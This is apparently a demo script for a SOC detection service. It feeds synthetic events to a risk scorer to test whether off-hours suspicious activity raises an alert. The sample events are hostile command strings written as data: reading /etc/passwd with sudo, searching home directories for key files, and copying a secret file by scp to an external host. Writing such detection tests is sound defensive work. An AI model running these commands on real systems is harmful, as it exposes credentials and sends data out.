"""
Demo 2: Suspicious user behavior.
- Off-hours activity (e.g. 2–4 AM)
- Sudo usage, access to sensitive paths
- Moderate upload (potential exfil)
- Expected: medium risk, possible alert.
"""

import asyncio
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from client_agent.agent import send_batch, make_event, DEFAULT_USER, DEFAULT_HOST


async def main():
    base = os.getenv("SOC_SERVER", "http://localhost:8000")
    events = [
        make_event("ls -la", hour=2),
        make_event("sudo cat /etc/passwd", privilege_escalation=True, hour=2),
        make_event("find /home -name '*.key'", hour=3),
        make_event("scp secret.txt user@external.com:/tmp/", bytes_uploaded=2_000_000, hour=4),
    ]
    out = await send_batch(base, events, DEFAULT_USER, DEFAULT_HOST)
    print("Risk score:", out.get("risk_score"))
    print("Severity:", out.get("severity"))
    print("Is threat:", out.get("is_threat"))
    print("Reasons:", out.get("reasons", [])[:5])


if __name__ == "__main__":
    asyncio.run(main())
